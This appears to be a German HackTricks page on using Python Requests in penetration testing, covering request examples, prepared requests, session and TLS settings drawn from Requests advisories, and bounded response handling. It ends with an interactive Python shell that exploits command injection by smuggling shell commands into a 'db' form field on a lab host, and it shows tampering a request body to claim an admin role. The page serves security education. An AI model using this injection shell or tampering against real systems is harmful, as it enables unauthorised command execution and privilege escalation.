# <span class="translation-source-anchor" id="web-requests"></span>Webanfragen

{{#include ../../banners/hacktricks-training.md}}

## Python Requests

Diese Beispiele verwenden die dokumentierten Request-Argumente, Response-Eigenschaften, Multipart-Dateitupel und Sessions von Requests.<sup>[[1]](#references)</sup> Die Beispiele mit `verify=False` deaktivieren die TLS-Zertifikatsprüfung und sollten auf kontrollierte Tests beschränkt bleiben.<sup>[[1]](#references)</sup>

```python
import random
import re
import string

import requests

url = "http://example.com:80/some/path.php"
params = {"p1":"value1", "p2":"value2"}
headers = {"User-Agent": "fake User Agent", "Fake header": "True value"}
cookies = {"PHPSESSID": "1234567890abcdef", "FakeCookie123": "456"}
proxies = {'http':'http://127.0.0.1:8080','https':'http://127.0.0.1:8080'}

#Regular Get requests sending parameters (params)
gr = requests.get(url, params=params, headers=headers, cookies=cookies, verify=False, allow_redirects=True)

code = gr.status_code
ret_headers = gr.headers
body_byte = gr.content
body_text = gr.text
ret_cookies = gr.cookies
is_redirect = gr.is_redirect
is_permanent_redirect = gr.is_permanent_redirect
float_seconds = gr.elapsed.total_seconds()

#Regular Post requests sending parameters (data)
pr = requests.post(url, data=params, headers=headers, cookies=cookies, verify=False, allow_redirects=True, proxies=proxies)

#Json Post requests sending parameters(json)
pr = requests.post(url, json=params, headers=headers, cookies=cookies, verify=False, allow_redirects=True, proxies=proxies)

#Post request sending a file(files) and extra values
filedict = {"<FILE_PARAMETER_NAME>" : ("filename.png", open("filename.png", 'rb').read(), "image/png")}
pr = requests.post(url, data={"submit": "submit"}, files=filedict)

#Useful for presenting results in boolean/time based injections
print(f"\rflag: {flag}{char}", end="")




##### Example Functions
target = "http://10.10.10.10:8000"
proxies = {}
s = requests.Session()

def register(username, password):
    resp = s.post(target + "/register", data={"username":username, "password":password, "submit": "Register"}, proxies=proxies, verify=0)
    return resp

def login(username, password):
    resp = s.post(target + "/login", data={"username":username, "password":password, "submit": "Login"}, proxies=proxies, verify=0)
    return resp

def get_info(name):
    resp = s.post(target + "/projects", data={"name":name, }, proxies=proxies, verify=0)
    guid = re.match('<a href="\/info\/([^"]*)">' + name + '</a>', resp.text)[1]
    return guid

def upload(guid, filename, data):
    resp = s.post(target + "/upload/" + guid, data={"submit": "upload"}, files={"file":(filename, data)}, proxies=proxies, verify=0)
    guid = re.match('"' + filename + '": "([^"]*)"', resp.text)[1]
    return guid

def json_search(guid, search_string):
    resp = s.post(target + "/api/search/" + guid + "/", json={"search":search_string}, headers={"Content-Type": "application/json"}, proxies=proxies, verify=0)
    return resp.json()

def get_random_string(guid, path):
    return ''.join(random.choice(string.ascii_letters) for i in range(10))
```

## <span class="translation-source-anchor" id="prepared-requests-for-payload-control"></span>Vorbereitete Requests zur Kontrolle der Payload

Ein `PreparedRequest` zeigt die endgültige URL, die Header und den codierten Body, bevor er gesendet wird. Erstellen Sie ihn mit `Session.prepare_request()` (statt mit `Request.prepare()`), wenn Sitzungscookies oder Authentifizierung angewendet werden müssen; wenn der vorbereitete Ablauf auch Proxy- und CA-Einstellungen aus der Umgebung berücksichtigen muss, führen Sie diese explizit mit `merge_environment_settings()` zusammen.<sup>[[1]](#references)</sup>

```python
s = requests.Session()
req = requests.Request("POST", url, data=b"role=user")
prepped = s.prepare_request(req)
prepped.body = b"role=admin%26debug%3D1"
prepped.headers["Content-Length"] = str(len(prepped.body))

env = s.merge_environment_settings(prepped.url, {}, None, None, None)
r = s.send(prepped, timeout=(3.05, 15), allow_redirects=False, **env)
print(r.request.headers)
print(r.request.body)
```

Das ist nützlich, wenn ein Exploit eine nicht standardmäßige Codierung benötigt oder wenn die erstellte Payload mit dem in `response.request` gespeicherten Request verglichen werden soll. Dies ist kein Werkzeug für rohe HTTP-Anfragen: Requests speichert Header in einer nicht zwischen Groß- und Kleinschreibung unterscheidenden Zuordnung, sodass beim Zuweisen eines doppelten Namens der vorherige Wert ersetzt wird. Verwenden Sie einen Sender auf niedrigerer Ebene für fehlerhafte Request-Zeilen oder unterschiedliche doppelte Felder `Content-Length`/`Transfer-Encoding`, die für [HTTP-Tests zu Request-Smuggling](../../pentesting-web/http-request-smuggling/README.md) benötigt werden.<sup>[[1]](#references)</sup>

## <span class="translation-source-anchor" id="session-isolation-implicit-credentials-and-tls-state"></span>Session-Isolierung, implizite Zugangsdaten und TLS-Status

Eine Session vertraut standardmäßig auf die Umgebungskonfiguration. Wenn keine explizite Authentifizierung angegeben ist, kann Requests Basic-Zugangsdaten aus `.netrc` beziehen; außerdem kann es Proxy-Konfigurationen und CA-Bundle-Pfade aus Umgebungsvariablen übernehmen. Deaktivieren Sie bei Skripten, die von Angreifern kontrollierte URLs abrufen, diese impliziten Eingaben und konfigurieren Sie ausschließlich den vorgesehenen Labor-Proxy bzw. die vorgesehene CA explizit. In Versionen vor 2.32.4 konnten bei einer bösartig erstellten URL `.netrc`-Zugangsdaten für den falschen Host ausgewählt werden. Ist ein Upgrade nicht möglich, ist `Session.trust_env = False` die dokumentierte Abhilfe.<sup>[[1]](#references)[[4]](#references)</sup>

```python
s = requests.Session()
s.trust_env = False
s.verify = "/path/to/lab-ca.pem"  # Prefer a lab CA over verify=False
s.proxies = {
    "http": "http://127.0.0.1:8080",
    "https": "http://127.0.0.1:8080",
}
```

Verwenden Sie eine Session mit `verify=False` getrennt von Sessions, die eine verifizierte TLS-Verbindung erfordern. In Requests-Versionen vor 2.32.0 konnte eine Verbindung, die zuerst mit `verify=False` geöffnet wurde, für spätere Anfragen an denselben Ursprung wiederverwendet werden, selbst wenn für diese Anfragen `verify=True` angegeben war; ein Upgrade behebt dieses Problem mit dem Pool-Status, aber durch die Isolierung lassen sich Exploit-Skripte auch leichter überprüfen.<sup>[[5]](#references)</sup>

## <span class="translation-source-anchor" id="reliable-exploit-loops"></span>Zuverlässige Exploit-Schleifen

Requests legt standardmäßig kein Timeout fest. Ein `(connect, read)`-Timeout ist keine Gesamtfrist in Echtzeit: Die Lese-Komponente begrenzt, wie lange der Client zwischen empfangenen Bytes wartet. Deaktivieren Sie automatische Weiterleitungen, wenn das Ziel den Wert von `Location` kontrolliert, und validieren Sie jeden Schritt, bevor Sie eine neue Anfrage senden. Sind Weiterleitungen aktiviert, prüfen Sie `response.history`. Verwenden Sie bei großen oder nicht vertrauenswürdigen Antworten `stream=True`, iterieren Sie in begrenzten Blöcken und schließen Sie die Antwort mit einem Kontextmanager, damit die Verbindung aus dem Pool freigegeben wird.<sup>[[1]](#references)</sup>

```python
limit = 2 * 1024 * 1024
body = bytearray()

with s.get(url, timeout=(3.05, 10), allow_redirects=False, stream=True) as r:
    print(r.status_code, r.headers.get("Location"))
    for chunk in r.iter_content(64 * 1024):
        if len(body) + len(chunk) > limit:
            raise ValueError("response exceeds limit")
        body.extend(chunk)
```

## <span class="translation-source-anchor" id="python-cmd-to-exploit-an-rce"></span>Python-Befehl zum Ausnutzen einer RCE

Die Befehlsschleife leitet sich von Pythons `Cmd` ab; ihre `default`-Methode verarbeitet nicht erkannte Befehlspräfixe, `cmdloop` leitet Eingabezeilen weiter und `re.DOTALL` ermöglicht es dem Extraktionsmuster, sich über mehrere Zeilen zu erstrecken.<sup>[[2]](#references)[[3]](#references)</sup>

```python
import requests
import re
from cmd import Cmd

class Terminal(Cmd):
    prompt = "Inject => "

    def default(self, args):
        output = RunCmd(args)
        print(output)

def RunCmd(cmd):
    data = { 'db': f'lol; echo -n "MYREGEXP"; {cmd}; echo -n "MYREGEXP2"' }
    r = requests.post('http://10.10.10.127/select', data=data)
    page = r.text
    m = re.search('MYREGEXP(.*?)MYREGEXP2', page, re.DOTALL)
    if m:
        return m.group(1)
    else:
        return 1


term = Terminal()
term.cmdloop()
```



## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Entwicklerschnittstelle von Requests](https://requests.readthedocs.io/en/stable/api/)
- [2] [Python `cmd` — Unterstützung für zeilenorientierte Befehlsinterpreter](https://docs.python.org/3/library/cmd.html)
- [3] [Python `re` — Operationen mit regulären Ausdrücken](https://docs.python.org/3/library/re.html)
- [4] [Bei Requests können über manipulierte URLs `.netrc`-Anmeldedaten offengelegt werden](https://github.com/psf/requests/security/advisories/GHSA-9hjg-9r4m-mvj7)
- [5] [Das Requests-Objekt `Session` überprüft Anfragen nicht, nachdem die erste Anfrage mit `verify=False` gestellt wurde](https://github.com/psf/requests/security/advisories/GHSA-9wx4-h78v-vm56)
{{#include ../../banners/hacktricks-training.md}}
